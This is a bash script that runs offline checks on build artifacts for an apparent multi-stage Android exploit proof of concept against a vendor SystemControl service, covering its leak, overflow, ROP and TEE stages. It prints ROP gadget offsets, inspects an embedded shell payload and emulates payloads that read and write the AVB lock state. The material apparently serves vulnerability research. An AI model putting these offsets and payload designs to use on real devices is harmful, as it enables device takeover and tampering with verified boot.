#!/usr/bin/env bash
# Offline verification for the SSM PoC build artifacts (no device contact).
# Writes evidence/build_verification.txt.
set -euo pipefail
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
cd "$ROOT"
OUT="$ROOT/evidence/build_verification.txt"
mkdir -p evidence

{
echo "== SSM PoC offline build verification =="
date -u
echo
echo "== tool versions =="
clang --version | head -2
patchelf --version
apksigner version 2>/dev/null | head -1 || true
echo
echo "== build artifacts =="
ls -la build/libssmpoc-*.so build/ssmpoc-info build/ssmpoc-leak build/ssmpoc-overflow-canary build/ssmpoc-overflow-lr build/ssmpoc-rop build/ssmpoc-probe build/ssmpoc-tee build/ssmpoc-teewrite build/ssmpoc-*-sdk34.apk
echo
echo "== ELF type =="
file build/libssmpoc-*.so
file build/ssmpoc-info build/ssmpoc-leak build/ssmpoc-overflow-canary build/ssmpoc-overflow-lr build/ssmpoc-rop build/ssmpoc-probe build/ssmpoc-tee build/ssmpoc-teewrite
echo
echo "== JNI symbol (must be Java_com_f01_poc_MainActivity_runPoc) =="
for v in info leak overflow-canary overflow-lr rop probe tee teewrite; do
  printf "%-28s " "$v"
  nm -D --defined-only "build/libssmpoc-$v.so" | awk '/Java_com_f01_poc_MainActivity_runPoc/{print $0}'
done
echo
echo "== HIDL undefined symbols (V1.1::ISystemControl::getService) =="
nm -D --undefined-only build/libssmpoc-leak.so | grep -E 'ISystemControl|systemcontrol' || true
echo
echo "== DT_NEEDED of libssmpoc-leak.so =="
readelf -dW build/libssmpoc-leak.so | grep NEEDED
echo
echo "== patched vendor interface libraries =="
readelf -dW libs/libsysctl_v11.so | grep -E 'SONAME|NEEDED'
readelf -dW libs/libsysctl_v10.so | grep SONAME
echo
echo "== V1.1 SSM exports =="
nm -D --defined-only libs/libsysctl_v11.so | grep -E 'sysSSM(Read|Write)NTypes'
echo
echo "== vtable slot resolution (offline APS2 decode) =="
python3 tools/decode_aps2_vtable.py | grep -E 'reloc_count|decoded:|vtable:|BpHwSystemControl.*(sysSSM|writeSysfsBin|getBootEnv|readSysfs)' || true
echo
echo "== stage-3 ROP artifact checks =="
strings -a build/libssmpoc-rop.so | grep -F 'SSM_ROP_PAYLOAD daemon_base=' || true
strings -a build/libssmpoc-rop.so | grep -F 'echo ROP_PROOF_OK > /mnt/vendor/param/pq/ssm_rop_proof' || true
echo "(payload builder folded offsets relative to leaked lr_clean = pie_base+0x2ed1a:"
echo " pop8 = lr_clean+0x418b -> pie_base+0x32ea5; call = lr_clean-0x17b5 -> pie_base+0x2d565;"
echo " system@plt = lr_clean+0x2f046 -> pie_base+0x5dd60)"
echo
echo "== stage-4 probe artifact checks =="
strings -a build/libssmpoc-probe.so | grep -E 'SSM_TEE_PROBE_BEGIN|tee_open_rw_rc|SECTION probe start|ROP_PROOF_OK' | sort -u || true
python3 - <<'PY'
data = open("build/libssmpoc-probe.so", "rb").read()
needle = b"P=/mnt/vendor/param/pq; T=$P/tee_probe; M=$P/ssm_rop_proof_s4;"
i = data.find(needle)
j = data.find(b"\x00", i) if i >= 0 else -1
cmd = data[i:j] if (i >= 0 and j > i) else b""
print("embedded stage-4 command len:", len(cmd),
      "| contains '>>':", b">>" in cmd,
      "| single-write echo builtin:", b'echo "$S" > $T' in cmd,
      "| printf present:", b"printf" in cmd,
      "| toybox id/ls/dd present:", any(x in cmd for x in (b"/vendor/bin/id", b"/vendor/bin/ls", b"/vendor/bin/dd")),
      "| fresh marker ssm_rop_proof_s4:", b"ssm_rop_proof_s4" in cmd)
print("command start:", cmd[:100].decode("utf-8", "replace"))
print("command tail :", cmd[-110:].decode("utf-8", "replace"))
PY
echo "(N = 0x50 + 954-char command + NUL, rounded to 4 = 1036 = 0x40c bytes; static_assert <= 4096)"
echo
echo "== stage-5/6 TEE AVB TA payload checks (read + write modes) =="
python3 tools/verify_stage5_payload.py || true
strings -a build/libssmpoc-tee.so | grep -E 'SSM_TEE_RESULT_A|SSM_TEE5_FIRE|mode=read_lock_state|tee_result' | sort -u | head -8 || true
strings -a build/libssmpoc-teewrite.so | grep -E 'SSM_TEE_RESULT_A|SSM_TEE6_FIRE|write_lock_state|tee_result|SSM_TEE6_NOTE' | sort -u | head -8 || true
python3 - <<'PY'
import sys
sys.path.insert(0, "reference")
import stage5_rop_design as d
p, log, uc = d.emulate(0x10000000, 0xEED7F7BD, lock_state=1, mode="read")
print("unicorn stage5 read lock_state=1: memcpy=%d open=%d ioctl=%d write=%r fault=%r chk_fail=%s"
      % (len(log["memcpy"]), len(log["open"]), len(log["ioctl"]), log["write"],
         log["fault"], log["stack_chk_fail"]))
inv = [e for e in log["ioctl"] if e["req"] == d.TEE_IOC_INVOKE][-1]
print("  read INVOKE func=%d attr=%d a0=0x%x session=0x%x"
      % (inv["func"], inv["attr"], inv["a0"], inv["session"]))
p, log, uc = d.emulate(0x10000000, 0xEED7F7BD, lock_state=1, mode="write")
inv = [e for e in log["ioctl"] if e["req"] == d.TEE_IOC_INVOKE][-1]
print("unicorn stage6 write: memcpy=%d open=%d ioctl=%d INVOKE func=%d attr=%d a0=%d "
      "write=%r fault=%r chk_fail=%s"
      % (len(log["memcpy"]), len(log["open"]), len(log["ioctl"]),
         inv["func"], inv["attr"], inv["a0"], log["write"],
         log["fault"], log["stack_chk_fail"]))
PY
echo
echo "== native teardown fix (sp.release(): no decStrong on a live sp) =="
python3 - <<'PY'
import re, subprocess
path = "build/libssmpoc-rop.so"
rd = subprocess.run(["readelf", "-SW", path], capture_output=True, text=True).stdout
plt = None
for line in rd.splitlines():
    m = re.search(r"\]\s+\.plt\s+PROGBITS\s+([0-9a-f]+)", line)
    if m:
        plt = int(m.group(1), 16)
rel = subprocess.run(["readelf", "-rW", path], capture_output=True, text=True).stdout
jumps = [l for l in rel.splitlines() if "R_ARM_JUMP_SLOT" in l]
idx = [i for i, l in enumerate(jumps) if "decStrong" in l]
if not idx:
    print("decStrong not imported")
else:
    stub = plt + 0x20 + 16 * idx[0]
    dis = subprocess.run(["objdump", "-d", path], capture_output=True, text=True).stdout
    calls = []
    for l in dis.splitlines():
        m = re.match(r"\s*([0-9a-f]+):.*\bbl\s+([0-9a-f]+)", l)
        if m and int(m.group(2), 16) == stub:
            calls.append("0x" + m.group(1))
    print(f"decStrong PLT stub=0x{stub:x} call_sites={len(calls)} {calls}")
    print("inline destructor sites are null-guarded: release() stores 0 to the sp slot")
    print("(observed: str 0,[sp,#836] for svc_sp and str 0,[sp,#96] for loop svc2_sp).")
PY
echo
echo "== APK verification =="
for f in build/ssmpoc-*-sdk34.apk; do
  echo "--- $f"
  apksigner verify --print-certs "$f" | head -4
  aapt2 dump badging "$f" 2>/dev/null | grep -E "^package:|^sdkVersion|^targetSdkVersion|^launchable-activity"
  unzip -l "$f" | awk '/lib\/armeabi-v7a|classes.dex|AndroidManifest/{print "   " $4 " (" $1 ")"}'
done
echo
echo "== embedded native library hashes (APK libf01poc.so vs build libssmpoc-variant.so) =="
python3 - <<'PY'
import hashlib, zipfile, glob, os
for apk in sorted(glob.glob("build/ssmpoc-*-sdk34.apk")):
    variant = os.path.basename(apk)[len("ssmpoc-"):-len("-sdk34.apk")]
    with zipfile.ZipFile(apk) as z:
        data = z.read("lib/armeabi-v7a/libf01poc.so")
        dex = z.read("classes.dex")
    so_variant = "rop" if variant == "visual" else variant
    want = open(f"build/libssmpoc-{so_variant}.so", "rb").read()
    print(f"{variant:16s} apk_lib_sha256={hashlib.sha256(data).hexdigest()[:16]} "
          f"matches_build={data == want} classes_dex={len(dex)}")
PY
echo
echo "== visual APK (on-screen UI) checks =="
strings -a build/apk_visual/dex/classes.dex | grep -E 'FIX APPLIED SUCCESSFULLY|ROP_PROOF_OK|SSM_ROP_MARKER|FAILED|SSM ROP PoC' | sort -u || true
sha256sum build/apk_visual/dex/classes.dex build/ssmpoc-visual-sdk34.apk
python3 - <<'PY'
import hashlib, zipfile
want = open("build/apk_visual/dex/classes.dex", "rb").read()
for apk in ("build/ssmpoc-visual-sdk34.apk", "build/ssmpoc-probe-sdk34.apk"):
    with zipfile.ZipFile(apk) as z:
        dex = z.read("classes.dex")
    print(apk, "embedded classes.dex matches build/apk_visual/dex/classes.dex:",
          dex == want, "sha256:", hashlib.sha256(dex).hexdigest()[:16])
PY
echo
echo "== classes.dex matches poc_f01 original =="
sha256sum libs/classes.dex
python3 - <<'PY'
import zipfile, hashlib
with zipfile.ZipFile("../poc_f01/build/f01poc-sdk34.apk") as z:
    print(hashlib.sha256(z.read("classes.dex")).hexdigest(), "(poc_f01 classes.dex)")
PY
echo
echo "== SHA256SUMS =="
cat build/SHA256SUMS
} > "$OUT"

echo "wrote $OUT"